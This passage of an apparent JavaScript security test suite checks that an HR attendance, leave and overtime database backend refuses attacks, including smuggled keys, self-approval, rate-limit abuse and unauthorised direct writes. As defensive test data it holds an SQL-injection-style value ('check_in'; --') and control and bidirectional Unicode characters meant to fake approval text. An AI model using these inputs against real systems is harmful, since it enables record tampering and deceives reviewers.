    await tryCall(w.e1, 'check_in', at(outside, 151));
    await tryCall(w.e1, 'check_in', at(inside));
    await tryCall(w.e1, 'ping_location', at(inside));
    await tryCall(w.e1, 'ping_location', at(outside));
    await tryCall(w.e2, 'ping_location', at(outside)); // not checked in
    await tryCall(w.wfh, 'check_in', at(outside));
    assert.deepEqual([...new Set(errors)].sort(), ['location_unclear', 'not_checked_in', 'out_of_zone']);
    const tables = await w.db.sql(`select c.oid::regclass::text as t from pg_class c where c.relkind in ('r', 'p')
      and c.relnamespace in ('public'::regnamespace, 'private'::regnamespace)`);
    for (const { t: tbl } of tables) {
      // Spec N keeps the first check-in's position in checkins.in_lat, in_lng, in_accuracy_m (NP tests); nowhere else.
      const hits = await w.db.sql(`select 1 from ${tbl} x where ${sent.map((_, i) => `(to_jsonb(x) - 'in_lat' - 'in_lng' - 'in_accuracy_m')::text like $${i + 1}`).join(' or ')}`,
        sent.map((s) => `%${s}%`));
      assert.deepEqual(hits, [], `${tbl} holds a sent coordinate`);
    }
  });

  test('Z-07 check_in and ping_location spend the per-user write budget (30 a minute)', async (t) => {
    const w = await world(t);
    await w.db.addZone({ by: w.hr });
    const fill = (who, n) => w.db.sql(`insert into private.rate_log (user_id, rpc) select $1, 'write' from generate_series(1, $2)`, [who.sub, n]);
    await fill(w.e1, 30);
    await rejectsWith(w.db.rpc(w.e1, 'check_in', at(HQ)), 'rate_limited');
    assert.deepEqual(await w.db.sql('select 1 from public.checkins where employee_id = $1', [w.e1.id]), []);
    await w.db.rpc(w.e2, 'check_in', at(HQ));
    await fill(w.e2, 29); // 1 (check_in) + 29 = 30
    await rejectsWith(w.db.rpc(w.e2, 'ping_location', at(HQ)), 'rate_limited');
    await w.db.ageRateLog();
    assert.ok(await w.db.rpc(w.e2, 'ping_location', at(HQ)), 'a minute later pings work again');
  });
});

// Slice D, "fix my times" (THREAT_MODEL 5.19). Tester's tests/db/corrections.test.js covers the happy paths and the order
// rules; these go after what an attacker would try: smuggled keys, self-approval by any route, cross-team, state oracles,
// whole-database side effects of a refused approval, every rate budget, direct access, and what each role can read.
describe('K: time corrections (slice D)', { skip: SKIP }, () => {
  const DAY = '2026-12-16';                       // a Wednesday; 13:00 UTC is 18:30 in India
  const NOW = `${DAY}T13:00:00Z`;
  const at = (w, fn, iso = NOW) => w.db.withClock(iso, fn);
  const ask = (w, who, p, iso) => at(w, () => w.db.rpc(who, 'request_correction', { p }), iso);
  const decide = (w, who, id, approve) => at(w, () => w.db.rpc(who, 'decide_correction', { p_id: id, p_approve: approve }));
  const p = (extra = {}) => ({ att_date: DAY, field: 'check_in', time: '09:30', reason: 'Forgot to press the button', ...extra });
  const requests = (db) => db.sql('select * from public.correction_requests order by id');
  // Everything a decision could touch, superuser view.
  const snapshot = async (db) => Promise.all(['public.checkins', 'public.attendance', 'public.attendance_audit', 'public.correction_requests']
    .map((tb) => db.sql(`select row_to_json(x)::text as r from ${tb} x order by 1`)));

  test('K-01 the request is always the caller\'s and always pending: smuggled keys change nothing', async (t) => {
    const w = await world(t);
    const r = await ask(w, w.e1, p({ employee_id: w.e2.id, status: 'approved', decided_by: w.hr.id, decided_at: NOW, new_time: '2026-12-16T00:00:00Z',
      id: 1, created_at: '2020-01-01T00:00:00Z' }));
    const [row] = await requests(w.db);
    assert.equal(row.employee_id, w.e1.id);
    assert.equal(row.status, 'pending');
    assert.equal(row.decided_by, null);
    assert.equal(new Date(row.new_time).toISOString(), '2026-12-16T04:00:00.000Z'); // 09:30 India, from "time" only
    assert.equal(new Date(row.created_at).toISOString(), new Date(NOW).toISOString());
    assert.equal(r.can_decide, false);
  });

  test('K-02 what can be asked: only check_in and check_out, the last 31 days, not the future; reason, note and zone name are plain text', async (t) => {
    const w = await world(t);
    for (const bad of [p({ att_date: '2026-11-14' }), p({ att_date: '2026-11-14', field: 'check_out' }), p({ att_date: '2026-12-17' }), p({ time: '18:31' }), // 32 days back, tomorrow, a minute ahead
      p({ field: 'CHECK_IN' }), p({ field: 'check_in ' }), p({ field: 'auto_out' }), p({ field: 'in_zone_id' }), p({ field: 'last_inside_at' }), p({ field: 'lunch_start' }), p({ field: 'lunch_end' }), // no lunch since spec M
      p({ field: "check_in'; --" }), p({ reason: 'x'.repeat(301) }), p({ att_date: '2026-12-16T00:00' }), p({ time: '09:30+05' })]) {
      await rejectsWith(ask(w, w.e1, bad), 'invalid_input');
    }
    // T-04 plain text: control characters and invisible or direction characters would let free text fake a second line or reverse
    // text on someone else's screen. One sample per refused range, both edges where the range is wider than one character.
    const BAD = ['\u0001', '\u0007', '\t', '\n', '\r', '\u001F', '\u007F', '\u0085', '\u009F', '\u200B', '\u200F', '\u202A', '\u202E',
      '\u2060', '\u2064', '\u2066', '\u2069', '\uFEFF'];
    const D = '2026-12-15';
    for (const c of BAD) {
      const code = c.codePointAt(0).toString(16);
      await rejectsWith(ask(w, w.e1, p({ reason: `late${c}Approved by HR` })), 'invalid_input').catch((e) => assert.fail(`reason U+${code}: ${e.message}`));
      await rejectsWith(at(w, () => w.db.rpc(w.sup, 'save_day', { p_date: D, p_rows: [row(w.e1, 'P', `ok${c}x`)] })), 'invalid_input')
        .catch((e) => assert.fail(`note U+${code}: ${e.message}`));
      await rejectsWith(at(w, () => w.db.rpc(w.hr, 'upsert_zone', { p: { name: `Site${c}A`, lat: 1, lng: 1 } })), 'invalid_input')
        .catch((e) => assert.fail(`zone name U+${code}: ${e.message}`));
    }
    assert.deepEqual(await w.db.sql('select 1 from public.attendance union all select 1 from public.zones'), []);
    assert.deepEqual(await requests(w.db), []);
    assert.ok(await ask(w, w.e1, p({ att_date: '2026-11-15', field: 'check_out', reason: 'Läuft — ಸರಿ 👍 (ok)' })), 'day 31 and non-Latin text are fine');
    assert.ok(await at(w, () => w.db.rpc(w.hr, 'upsert_zone', { p: { name: 'ಕಚೇರಿ Site — 2', lat: 1, lng: 1 } })), 'plain non-Latin zone names are fine');
  });

  test('K-03 who decides: HR only (no supervisor, not even for their team, since 2026-12-16), nobody their own, no employee, nobody twice; refusals leave no trace', async (t) => {
    const w = await world(t);
    const mine = await ask(w, w.sup, p());
    const hrs = await ask(w, w.hr, p());
    const e1 = await ask(w, w.e1, p());
    const e4 = await ask(w, w.e4, p());
    const before = await snapshot(w.db);
    for (const [who, r] of [[w.sup, mine], [w.hr, hrs], [w.sup, e1], [w.sup2, e1], [w.sup, e4], [w.sup, hrs], [w.e2, e1], [w.e1, e1], [w.wfh, e1]]) {
      for (const approve of [true, false]) await rejectsWith(decide(w, who, r.id, approve), 'forbidden');
    }
    assert.deepEqual(await snapshot(w.db), before);
    await decide(w, w.hr2, e1.id, false);
    for (const approve of [true, false]) {
      await rejectsWith(decide(w, w.hr, e1.id, approve), 'already_decided');
      await rejectsWith(decide(w, w.sup2, e1.id, approve), 'forbidden'); // an outsider learns nothing about the state
    }
    assert.equal((await requests(w.db)).find((r) => r.id === e1.id).status, 'rejected');
  });

  test('K-04 an approval that would break the order changes nothing anywhere: no time, no audit, no mark, still pending', async (t) => {
    const w = await world(t);
    await w.db.sql(`insert into public.checkins (employee_id, att_date, check_in, lunch_start, lunch_end, check_out) values ($1, $2, $3, $4, $5, $6)`,
      [w.e1.id, DAY, `${DAY}T04:00:00Z`, `${DAY}T07:00:00Z`, `${DAY}T07:45:00Z`, `${DAY}T12:30:00Z`]);
    for (const [field, time] of [['check_in', '18:15'], ['check_out', '09:00']]) { // spec M: lunch fields are refused when asked (invalid_input)
      const r = await ask(w, w.e1, p({ field, time }));
      const before = await snapshot(w.db);
      for (const who of [w.hr, w.hr2]) {
        await rejectsWith(decide(w, who, r.id, true), 'invalid_input');
        assert.deepEqual(await snapshot(w.db), before, `${field} by ${who.email}`);
      }
      await decide(w, w.hr, r.id, false);
    }
    assert.deepEqual(await w.db.sql(`select 1 from public.attendance_audit where action = 'checkin_change'`), []);
  });

  test('K-05 rate limits: request_correction and decide_correction spend the write budget, get_corrections the read budget', async (t) => {
    const w = await world(t);
    const fill = (who, cls, n) => w.db.sql(`insert into private.rate_log (user_id, rpc, called_at) select $1, $2, $3 from generate_series(1, $4)`,
      [who.sub, cls, NOW, n]);
    const r = await ask(w, w.e1, p());
    await fill(w.e2, 'write', 30);
    await rejectsWith(ask(w, w.e2, p()), 'rate_limited');
    await fill(w.hr, 'write', 30);
    await rejectsWith(decide(w, w.hr, r.id, true), 'rate_limited');
    await fill(w.e1, 'read', 60);
    await rejectsWith(at(w, () => w.db.rpc(w.e1, 'get_corrections')), 'rate_limited');
    assert.equal((await requests(w.db)).length, 1);
    assert.equal((await requests(w.db))[0].status, 'pending');
  });

  test('K-06 correction_requests: no direct read or write by anon or any role; anon calls none of the RPCs', async (t) => {
    const w = await world(t);
    const r = await ask(w, w.e1, p());
    const writes = [
      `insert into public.correction_requests (employee_id, att_date, field, new_time, reason) values ('${w.e1.id}', current_date, 'check_in', now(), 'x')`,
      // one column each, no WHERE (it needs SELECT): a single-column grant must not slip past, since RLS with no policy updates nothing silently
      `update public.correction_requests set status = 'rejected'`,
      `update public.correction_requests set reason = 'changed'`,
      `update public.correction_requests set decided_by = '${w.hr.id}'`,
      ['delete', `from public.correction_requests where id = ${r.id}`].join(' '),
    ];
    for (const who of ['anon', w.e1, w.sup, w.hr]) {
      for (const q of ['select * from public.correction_requests', ...writes]) await denied(w.db.query(who, q));
    }
    for (const q of [`select public.request_correction('{}'::jsonb)`, `select public.get_corrections()`, `select public.decide_correction(${r.id}, true)`,
      `select private.correction_json(r, p) from public.correction_requests r, public.profiles p`]) {
      await denied(w.db.query('anon', q));
    }
    await denied(w.db.query(w.e1, `select private.correction_json(null::public.correction_requests, null::public.profiles)`));
  });

  test('K-07 get_corrections shows each role only what it may see, with no email, uuid of the decider, or position', async (t) => {
    const w = await world(t);
    const ids = {};
    for (const who of ['e1', 'e2', 'e4', 'free', 'sup', 'sup2', 'hr', 'hr2']) ids[who] = (await ask(w, w[who], p())).id;
    const seen = async (who) => (await at(w, () => w.db.rpc(w[who], 'get_corrections', { p_status: 'all' }))).map((r) => r.id).sort((a, b) => a - b);
    const of = (...names) => names.map((n) => ids[n]).sort((a, b) => a - b);
    assert.deepEqual(await seen('e1'), of('e1'));
    assert.deepEqual(await seen('e4'), of('e4'));
    assert.deepEqual(await seen('free'), of('free'));
    assert.deepEqual(await seen('sup'), of('sup')); // fix-my-times are HR only since 2026-12-16
    assert.deepEqual(await seen('sup2'), of('sup2'));
    assert.deepEqual(await seen('hr'), Object.values(ids).sort((a, b) => a - b));
    await rejectsWith(at(w, () => w.db.rpc(w.stranger, 'get_corrections')), 'not_registered');
    const [one] = await at(w, () => w.db.rpc(w.sup, 'get_corrections', { p_status: 'all' }));
    assert.deepEqual(Object.keys(one).sort(), ['att_date', 'can_decide', 'created_at', 'decided_at', 'decided_by_name', 'employee_id', 'field',
      'full_name', 'id', 'new_time', 'reason', 'status']);
    assert.doesNotMatch(JSON.stringify(await at(w, () => w.db.rpc(w.hr, 'get_corrections', { p_status: 'all' }))), /@/);
  });

  test('K-08 a supervisor cannot mark attendance through an approval (forbidden: HR only since 2026-12-16), nor by save_day outside their 7 days', async (t) => {
    const w = await world(t);
    const old = '2026-11-26'; // a Thursday, 20 days back: inside the 31-day request window, outside the supervisor's 7
    const r = await ask(w, w.e1, p({ att_date: old }));
    await rejectsWith(at(w, () => w.db.rpc(w.sup, 'save_day', { p_date: old, p_rows: [row(w.e1, 'P')] })), 'date_locked');
    await rejectsWith(decide(w, w.sup, r.id, true), 'forbidden');
    assert.deepEqual(await w.db.sql('select status from public.attendance where employee_id = $1 and att_date = $2', [w.e1.id, old]), [],
      'T-04 marks P on an approved forgotten check-in: a supervisor must not reach a day save_day refuses them');
  });
});

// Slice F, holidays (THREAT_MODEL 5.20). Tester's tests/db/holidays.test.js covers HR-only writes, direct access, plain text and
// the audit; these add the role read at call time, smuggled keys, and the India date at the midnight edge.
describe('HD: holidays (slice F)', { skip: SKIP }, () => {
  const NOW = '2026-12-16T13:00:00Z';
  const THU = '2026-12-17';
  const at = (w, fn, iso = NOW) => w.db.withClock(iso, fn);
  const put = (w, who, p) => at(w, () => w.db.rpc(who, 'upsert_holiday', { p }));
  const state = (db) => Promise.all([db.sql('select row_to_json(h)::text as r from public.holidays h order by 1'),
    db.sql(`select count(*)::int as n from public.attendance_audit where action = 'holiday_change'`)]);

  test('HD-01 only HR as of now changes holidays: a demoted HR is refused; smuggled keys change nothing', async (t) => {
    const w = await world(t);
    await put(w, w.hr2, { holiday_date: THU, name: 'Pongal' });
    await at(w, () => w.db.rpc(w.hr, 'set_role', { p_profile: w.hr2.id, p_role: 'supervisor' }));
    const before = await state(w.db);
    await rejectsWith(put(w, w.hr2, { holiday_date: THU, name: 'Renamed' }), 'forbidden');
    await rejectsWith(put(w, w.hr2, { holiday_date: '2026-12-24', name: 'New' }), 'forbidden');
    await rejectsWith(at(w, () => w.db.rpc(w.hr2, 'delete_holiday', { p_date: THU })), 'forbidden');
    assert.deepEqual(await state(w.db), before);
    await put(w, w.hr, { holiday_date: '2026-12-24', name: 'Eve', created_by: w.e1.id, id: 1, created_at: '2020-01-01T00:00:00Z' });
    const [h] = await w.db.sql(`select row_to_json(h) as r from public.holidays h where holiday_date = '2026-12-24'`);
    if ('created_by' in h.r) assert.equal(h.r.created_by, w.hr.id);
    if ('created_at' in h.r) assert.equal(new Date(h.r.created_at).toISOString(), new Date(NOW).toISOString());
  });

  test('HD-02 "like a Sunday" uses the India date: a check-in at 01:30 IST on the holiday marks nothing, on the next day marks P', async (t) => {
    const w = await world(t);
    await put(w, w.hr, { holiday_date: THU, name: 'Pongal' });
    await at(w, () => w.db.rpc(w.e1, 'check_in'), '2026-12-16T20:00:00Z'); // 2026-12-17 01:30 in India, still the 16th in UTC
    await at(w, () => w.db.rpc(w.e2, 'check_in'), '2026-12-17T20:00:00Z'); // 2026-12-18 01:30 in India, still the 17th in UTC
    const marks = await w.db.sql(`select employee_id, att_date::text as d, status from public.attendance where employee_id in ($1, $2) order by 1`,
      [w.e1.id, w.e2.id]);
    assert.deepEqual(marks, [{ employee_id: w.e2.id, d: '2026-12-18', status: 'P' }]);
    assert.equal((await w.db.sql('select att_date::text as d from public.checkins where employee_id = $1', [w.e1.id]))[0].d, THU);
  });
});

// Slice I, work rules (THREAT_MODEL 5.21): HR only, only from today (India date) on, every change audited, no direct access.
describe('WR: work rules (slice I)', { skip: SKIP }, () => {
  const NOW = '2026-12-16T13:00:00Z';
  const at = (w, fn, iso = NOW) => w.db.withClock(iso, fn);
  const set = (w, who, p, iso) => at(w, () => w.db.rpc(who, 'set_work_rules', { p }), iso);
  const rule = (extra = {}) => ({ effective_from: '2026-12-20', start_min: 570, grace_min: 10, full_min: 510, lunch_min: 45, ...extra });
  const state = (db) => Promise.all([db.sql('select row_to_json(r)::text as r from public.work_rules r order by 1'),
    db.sql(`select row_to_json(a)::text as r from public.attendance_audit a where action = 'rules_change' order by id`)]);

  test('WR-01 only HR as of now sets rules: employee, supervisor, demoted HR, deactivated and unknown users are refused; nothing changes', async (t) => {
    const w = await world(t);
    await at(w, () => w.db.rpc(w.hr, 'set_role', { p_profile: w.hr2.id, p_role: 'supervisor' }));
    const before = await state(w.db);
    for (const who of [w.e1, w.sup, w.hr2, w.free]) await rejectsWith(set(w, who, rule()), 'forbidden');
    await rejectsWith(set(w, w.stranger, rule()), 'not_registered');
    await rejectsWith(set(w, w.off, rule()), 'inactive');
    await denied(set(w, 'anon', rule()));
    await denied(at(w, () => w.db.rpc('anon', 'get_work_rules')));
    assert.deepEqual(await state(w.db), before);
  });

  test('WR-02 rules start today or later on the India date, written YYYY-MM-DD; past dates, the seed row and out-of-range values change nothing', async (t) => {
    const w = await world(t);
    const before = await state(w.db);
    const late = '2026-12-16T20:00:00Z'; // already 2026-12-17 01:30 in India
    await rejectsWith(set(w, w.hr, rule({ effective_from: '2026-12-16' }), late), 'rules_past');
    for (const d of ['2026-01-01', '2026-12-15', '1970-01-01']) await rejectsWith(set(w, w.hr, rule({ effective_from: d })), 'rules_past');
    for (const bad of [{ start_min: 1440 }, { start_min: -1 }, { grace_min: 121 }, { full_min: 59 }, { full_min: 721 }, { lunch_min: 241 },
      { start_min: '9.5' }, { start_min: null }, { effective_from: '2026-02-30' }]) {
      await rejectsWith(set(w, w.hr, rule(bad)), 'invalid_input');
    }
    await rejectsWith(at(w, () => w.db.rpc(w.hr, 'set_work_rules', { p: [1] })), 'invalid_input');
    assert.deepEqual(await state(w.db), before);
    await set(w, w.hr, rule({ effective_from: '2026-12-17' }), late); // today in India: allowed
    // Only YYYY-MM-DD, as every other RPC: Postgres also reads words (UTC 'today', 'infinity') and other layouts as dates, and with no
    // delete RPC an 'infinity' rule could never be removed.
    for (const d of ['tomorrow', 'today', 'infinity', '+infinity', '20261220', ' 2026-12-20 ', '2026-12-20 23:59']) {
      await rejectsWith(set(w, w.hr, rule({ effective_from: d })), 'invalid_input').catch((e) => assert.fail(`effective_from ${JSON.stringify(d)}: ${e.message}`));
    }
  });

  test('WR-03 every accepted change is audited by the HR who made it, with the old and new values; smuggled keys change nothing', async (t) => {
    const w = await world(t);
    await set(w, w.hr, rule({ updated_by: w.e1.id, updated_at: '2020-01-01T00:00:00Z', changed_by: w.e1.id }));
    const who = async () => (await w.db.sql("select updated_by, updated_at from public.work_rules where effective_from = '2026-12-20'"))[0];
    assert.equal((await who()).updated_by, w.hr.id);
    assert.equal(new Date((await who()).updated_at).toISOString(), new Date(NOW).toISOString());
    await set(w, w.hr2, rule({ start_min: 600 }));
    const [r] = await w.db.sql(`select updated_by, updated_at, start_min from public.work_rules where effective_from = '2026-12-20'`);
    assert.equal(r.updated_by, w.hr2.id);
    assert.equal(new Date(r.updated_at).toISOString(), new Date(NOW).toISOString());
    const audit = await w.db.sql(`select changed_by, att_date::text as d, old_value, new_value from public.attendance_audit
      where action = 'rules_change' order by id`);
    assert.deepEqual(audit.map((a) => [a.changed_by, a.d, a.old_value && JSON.parse(a.old_value).start_min, JSON.parse(a.new_value).start_min]),
      [[w.hr.id, '2026-12-20', null, 570], [w.hr2.id, '2026-12-20', 570, 600]]);
  });

  test('WR-04 work_rules: no direct read or write by anon or any role; set uses the write budget, get the read budget', async (t) => {
    const w = await world(t);
    for (const who of ['anon', w.e1, w.sup, w.hr]) {
      for (const q of ['select * from public.work_rules', `insert into public.work_rules (effective_from, start_min, grace_min, full_min, lunch_min)
        values ('2026-12-30', 0, 0, 60, 0)`, 'update public.work_rules set grace_min = 120', ['delete', 'from public.work_rules'].join(' ')]) {
        await denied(w.db.query(who, q));
      }
    }
    const fill = (who, cls, n) => w.db.sql(`insert into private.rate_log (user_id, rpc, called_at) select $1, $2, $3 from generate_series(1, $4)`,
      [who.sub, cls, NOW, n]);
    const rules = async () => (await w.db.sql('select count(*)::int as n from public.work_rules'))[0].n;
    const seeded = await rules(); // the first rule and spec M's 2026-12-18 rule
    await fill(w.hr, 'write', 30);
    await rejectsWith(set(w, w.hr, rule()), 'rate_limited');
    await fill(w.e1, 'read', 60);
    await rejectsWith(at(w, () => w.db.rpc(w.e1, 'get_work_rules')), 'rate_limited');
    assert.equal(await rules(), seeded);
  });
});

describe('LV: leave requests (slice G)', { skip: SKIP }, () => {
  const NOW = '2026-12-16T13:00:00Z'; // a Wednesday
  const at = (w, fn, iso = NOW) => w.db.withClock(iso, fn);
  const ask = (w, who, p) => at(w, () => w.db.rpc(who, 'request_leave', { p }));
  const decide = (w, who, id, approve, iso) => at(w, () => w.db.rpc(who, 'decide_leave', { p_id: id, p_approve: approve }), iso);
  const cancel = (w, who, id) => at(w, () => w.db.rpc(who, 'cancel_leave', { p_id: id }));
  const p = (extra = {}) => ({ code: 'CL', from_date: '2026-12-21', to_date: '2026-12-22', reason: 'Family function', ...extra });
  const snapshot = (db) => Promise.all(['public.leave_requests', 'public.attendance', 'public.attendance_audit']
    .map((tb) => db.sql(`select row_to_json(x)::text as r from ${tb} x order by 1`)));

  test('LV-01 only leave codes, only for yourself, always pending: P, OD, HOL, A and look-alikes are refused; smuggled keys change nothing', async (t) => {
    const w = await world(t);
    for (const code of ['P', 'OD', 'HOL', 'A', 'WFH', 'cl', 'CL ', null]) await rejectsWith(ask(w, w.e1, p({ code })), 'invalid_input');
    await ask(w, w.e1, p({ employee_id: w.e2.id, status: 'approved', decided_by: w.hr.id, decided_at: NOW, id: 1, created_at: '2020-01-01T00:00:00Z' }));
    const rows = await w.db.sql('select employee_id, status, decided_by, created_at from public.leave_requests');
    assert.deepEqual(rows.map((r) => [r.employee_id, r.status, r.decided_by, new Date(r.created_at).toISOString()]),
      [[w.e1.id, 'pending', null, new Date(NOW).toISOString()]]);
    assert.deepEqual(await w.db.sql('select 1 from public.attendance'), []);
  });

  test('LV-02 refused decisions and cancels leave no trace: own, any supervisor (HR only since 2026-12-16), employee, twice, someone else\'s cancel', async (t) => {
    const w = await world(t);
    const mine = await ask(w, w.sup, p());
    const hrs = await ask(w, w.hr, p());
    const e1 = await ask(w, w.e1, p());
    const e4 = await ask(w, w.e4, p());
    const old = await ask(w, w.e2, p({ from_date: '2026-12-10', to_date: '2026-12-11' })); // 6 days back when asked
    const before = await snapshot(w.db);
    for (const [who, r] of [[w.sup, mine], [w.hr, hrs], [w.sup, e1], [w.sup2, e1], [w.sup, e4], [w.e2, e1], [w.e1, e1]]) {
      for (const approve of [true, false]) await rejectsWith(decide(w, who, r.id, approve), 'forbidden');
    }
    await rejectsWith(decide(w, w.sup, old.id, true, '2026-12-20T05:00:00Z'), 'forbidden'); // now 10 days back: still forbidden, not date_locked
    for (const [who, r] of [[w.sup, e1], [w.hr, e1], [w.e2, e1], [w.e1, e4]]) await rejectsWith(cancel(w, who, r.id), 'forbidden');
    assert.deepEqual(await snapshot(w.db), before);
    await decide(w, w.hr, e1.id, true);
    await rejectsWith(cancel(w, w.e1, e1.id), 'already_decided'); // approved leave is removed by HR in Mark attendance, not by its owner
    for (const approve of [true, false]) await rejectsWith(decide(w, w.sup2, e1.id, approve), 'forbidden'); // outsiders never learn the state
    assert.equal((await w.db.sql(`select count(*)::int as n from public.attendance where employee_id = $1 and status = 'CL'`, [w.e1.id]))[0].n, 2);
  });

  test('LV-04 leave_requests: no direct read or write, one column at a time; anon calls nothing; helpers closed; no email; every RPC is budgeted', async (t) => {
    const w = await world(t);
    const r = await ask(w, w.e1, p());
    const writes = [`insert into public.leave_requests (employee_id, from_date, to_date, code, reason) values ('${w.e1.id}', current_date, current_date, 'CL', 'x')`,
      "update public.leave_requests set status = 'approved'", "update public.leave_requests set code = 'CO'", 'update public.leave_requests set to_date = from_date',
      ['delete', 'from public.leave_requests'].join(' ')];
    for (const who of ['anon', w.e1, w.sup, w.hr]) {
      for (const q of ['select * from public.leave_requests', ...writes]) await denied(w.db.query(who, q));
    }
    for (const q of [`select public.request_leave('{}'::jsonb)`, 'select public.get_leave_requests()', `select public.decide_leave(${r.id}, true)`,
      `select public.cancel_leave(${r.id})`]) {
      await denied(w.db.query('anon', q));
    }
    for (const q of [`select private.comp_off_left('${w.e1.id}')`, "select private.leave_days(current_date, current_date, 'CL')",
      'select private.leave_json(null::public.leave_requests, null::public.profiles)']) {
      await denied(w.db.query(w.e1, q));
    }
    assert.doesNotMatch(JSON.stringify(await at(w, () => w.db.rpc(w.hr, 'get_leave_requests', { p_status: 'all' }))), /@/);
    const fill = (who, cls, n) => w.db.sql(`insert into private.rate_log (user_id, rpc, called_at) select $1, $2, $3 from generate_series(1, $4)`,
      [who.sub, cls, NOW, n]);
    await fill(w.e1, 'write', 30);
    await rejectsWith(ask(w, w.e1, p({ from_date: '2026-12-28', to_date: '2026-12-28' })), 'rate_limited');
    await rejectsWith(cancel(w, w.e1, r.id), 'rate_limited');
    await fill(w.hr, 'write', 30); // HR decides leave since 2026-12-16
    await rejectsWith(decide(w, w.hr, r.id, true), 'rate_limited');
    await fill(w.e2, 'read', 60);
    await rejectsWith(at(w, () => w.db.rpc(w.e2, 'get_leave_requests')), 'rate_limited');
    assert.equal((await w.db.sql('select status from public.leave_requests'))[0].status, 'pending');
  });
});

// Slice O, overtime (THREAT_MODEL 5.24). Approved overtime earns a labourer 1 comp-off day per 8 hours, and a supervisor
// approves their team's entries, so the entry's times are the comp-off. They must be backed by the day's check-in.
describe('OT: overtime (slice O)', { skip: SKIP }, () => {
  const NOW = '2026-12-16T13:00:00Z'; // Wednesday 18:30 India
  const at = (w, fn) => w.db.withClock(NOW, fn);
  const appCode = (e) => assert.match(e.message, /^[a-z_]+$/, `a refusal, not a broken call: ${e.message}`);

  test('OT-01 overtime earns comp-off only for time the person was checked in beyond the working day', async (t) => {
    const w = await world(t);
    await w.db.sql(`update public.profiles set worker_type = 'labour' where id = $1`, [w.e1.id]);
    // Monday: an ordinary 09:30 to 18:30 India day. Tuesday: no check-in at all.
    await w.db.sql(`insert into public.checkins (employee_id, att_date, check_in, check_out) values ($1, '2026-12-14', '2026-12-14T04:00:00Z', '2026-12-14T13:00:00Z')`, [w.e1.id]);
    for (const [day, from, to] of [['2026-12-14', '00:00', '23:59'], ['2026-12-15', '06:00', '23:59']]) {
      let r;
      try { r = await at(w, () => w.db.rpc(w.e1, 'request_overtime', { p: { att_date: day, from, to, note: 'Extra work' } })); } catch (e) { appCode(e); continue; }
      try { await at(w, () => w.db.rpc(w.sup, 'decide_overtime', { p_id: r.id, p_approve: true })); } catch (e) { appCode(e); }
    }
    const [mine] = await at(w, () => w.db.rpc(w.hr, 'get_comp_off', { p_employee: w.e1.id }));
    assert.equal(Number(mine.earned), 0, 'claimed hours the check-ins do not show earn nothing (today: 5 comp-off days from two entries)');
  });

  test('OT-02 a zone-exit automatic check-out is evidence: overtime ends when the person left the site, not at 23:59', async (t) => {
    const w = await world(t);
    await w.db.sql(`update public.profiles set worker_type = 'labour' where id = $1`, [w.e1.id]);
    // What ping_location writes when someone checked in inside a zone and walked out at 18:30 India: auto_out, stamped at the last time inside.
    for (const d of ['2026-12-14', '2026-12-15']) {
      await w.db.sql(`insert into public.checkins (employee_id, att_date, check_in, check_out, auto_out) values ($1, $2, $3, $4, true)`,
        [w.e1.id, d, `${d}T04:00:00Z`, `${d}T13:00:00Z`]);
      let r;
      try { r = await at(w, () => w.db.rpc(w.e1, 'request_overtime', { p: { att_date: d, from: '18:00', to: '23:59', note: 'Extra work' } })); } catch (e) { appCode(e); continue; }
      try { await at(w, () => w.db.rpc(w.sup, 'decide_overtime', { p_id: r.id, p_approve: true })); } catch (e) { appCode(e); }
    }
    const [mine] = await at(w, () => w.db.rpc(w.hr, 'get_comp_off', { p_employee: w.e1.id }));
    assert.equal(Number(mine.earned), 0, 'at most 30 minutes a day were worked after 18:00 (today: 1 comp-off day)');
  });
});

// Spec N (N4 to N9): the day's first check-in keeps the phone's position in public.checkins (in_lat, in_lng, in_accuracy_m).
// Only HR reads it, it goes nowhere else (audit, corrections, export, rate log), and the nightly job erases it 90 days after its
// day (THREAT_MODEL 5.29). The Drive backup carries it by design (N9). Todo until the backend lands the columns.
describe('NP: check-in positions (Spec N)', { skip: SKIP }, () => {
  const DAY = '2026-12-16';                  // a Wednesday
  const MORNING = `${DAY}T04:00:00Z`;        // 09:30 India
  const at = (w, fn, iso = MORNING) => w.db.withClock(iso, fn);
  const POS = { lat: 13.08271357913, lng: 80.27072468024, acc: 11.97531864 };  // inside HQ; 7+ digit runs that no time, id or other value can hold by chance
  const DIGITS = ['1357913', '2468024', '97531864'];
  const KEYS = /"in_(lat|lng|accuracy_m)"/;
  const sent = { p_lat: POS.lat, p_lng: POS.lng, p_accuracy: POS.acc };
  const landed = async (t, db) => (await db.sql(`select 1 from information_schema.columns where table_schema = 'public'
      and table_name = 'checkins' and column_name in ('in_lat', 'in_lng', 'in_accuracy_m')`)).length === 3
    || (t.todo('pending Spec N: public.checkins has no in_lat, in_lng, in_accuracy_m yet'), false);
  const leaks = (what, value) => {
    const text = JSON.stringify(value ?? null);
    return [...(KEYS.test(text) ? [`${what}: a position key`] : []), ...DIGITS.filter((d) => text.includes(d)).map((d) => `${what}: ${d}`)];
  };
  const setPositions = (db) => db.sql(`update public.checkins set in_lat = $1, in_lng = $2, in_accuracy_m = $3`, [POS.lat, POS.lng, POS.acc]);
  // Every nightly job schema.sql schedules, run once as the scheduler would (no pg_cron in PGlite).
  const nightly = (db) => [...readFileSync(new URL('../supabase/schema.sql', import.meta.url), 'utf8')
    .matchAll(/cron\.schedule\('[\w-]+',\s*'[^']*',\s*'(select private\.\w+\(\))'\)/g)].map((m) => m[1]);

  test('NP-01 no RPC gives a non-HR caller a saved position (keys or values); HR does see it', async (t) => {
    const w = await world(t);
    if (!(await landed(t, w.db))) return;
    await w.db.addZone({ by: w.hr });
    const found = [];
    const name = (who) => ['e1', 'e2', 'sup', 'sup2', 'wfh', 'e4', 'hr'].find((k) => w[k] === who);
    for (const who of [w.e1, w.e2, w.sup, w.wfh, w.e4, w.hr]) {
      const r = await at(w, () => w.db.rpc(who, 'check_in', sent));
      if (who !== w.hr) found.push(...leaks(`check_in reply to ${name(who)}`, r));  // N6: not even the person's own
    }
    await setPositions(w.db);  // every row of the day now holds a position, whatever check_in kept
    for (const [fn, args] of [['ping_location', sent], ['check_out', sent]]) {
      found.push(...leaks(`${fn} reply`, await at(w, () => w.db.rpc(w.e1, fn, args), `${DAY}T05:00:00Z`).catch(() => null)));
    }
    const targets = [undefined, w.e1.id, w.e2.id, w.sup.id, w.wfh.id, w.e4.id, w.hr.id];
    const o7 = /supervisor/.test((await w.db.sql(`select prosrc from pg_proc where proname = 'position_json'`))[0]?.prosrc ?? '');
